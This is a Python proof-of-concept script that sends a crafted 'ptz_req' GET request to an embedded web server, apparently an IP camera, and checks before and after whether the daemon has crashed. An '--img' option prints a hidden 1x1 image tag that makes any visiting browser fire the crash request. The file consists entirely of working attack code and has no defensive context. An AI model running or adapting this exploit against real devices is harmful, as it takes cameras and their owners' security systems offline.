import socket
import sys
import time

TIMEOUT = 12
CRASH_PATH = "/Login.htm?command=ptz_req&req=start&channel=1"


def send(host, port, payload, timeout=TIMEOUT):
    try:
        s = socket.create_connection((host, port), timeout=timeout)
    except OSError as e:
        return None, str(e)
    s.settimeout(timeout)
    try:
        s.sendall(payload)
        buf = b""
        while len(buf) < 200000:
            chunk = s.recv(16384)
            if not chunk:
                break
            buf += chunk
        return buf, None
    except Exception as e:
        return buf if 'buf' in dir() else b"", str(e)
    finally:
        s.close()


def alive(host, port):
    reply, err = send(host, port,
                      f"GET / HTTP/1.0\r\nHost: {host}\r\n\r\n".encode())
    if err and not reply:
        return f"DEAD ({err})"
    body = reply.partition(b"\r\n\r\n")[2]
    return f"ALIVE ({len(body)} bytes)" if body else "EMPTY"


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        return 1

    target = sys.argv[1]
    make_img = "--img" in sys.argv

    host, _, p = target.rpartition(":")
    if not host:
        host, p = p, "80"
    try:
        port = int(p)
    except ValueError:
        print(f"[!] bad port in {target!r}")
        return 1

    if make_img:
        print(f'<img src="http://{host}:{port}{CRASH_PATH}" '
              f'width="1" height="1">')
        return 0

    print(f"[*] {host}:{port}")
    print(f"[*] before : {alive(host, port)}")

    req = (f"GET {CRASH_PATH} HTTP/1.0\r\n"
           f"Host: {host}\r\n"
           f"Connection: close\r\n\r\n").encode()

    print(f"[*] GET {CRASH_PATH}")
    reply, err = send(host, port, req)

    if reply:
        status = reply.split(b"\r\n", 1)[0].decode("latin-1", "replace")
        body = reply.partition(b"\r\n\r\n")[2]
        print(f"[*] reply  : {status or '<none>'} | {len(body)} bytes")
    else:
        print(f"[!] no reply ({err})")

    print("[*] waiting 8s")
    time.sleep(8)

    after = alive(host, port)
    print(f"[*] after  : {after}")
    if after.startswith("DEAD"):
        print("[+] daemon down")
    elif after.startswith("EMPTY"):
        print("[+] empty response - possible restart")
    else:
        print("[-] survived")

    return 0


if __name__ == "__main__":
    sys.exit(main())
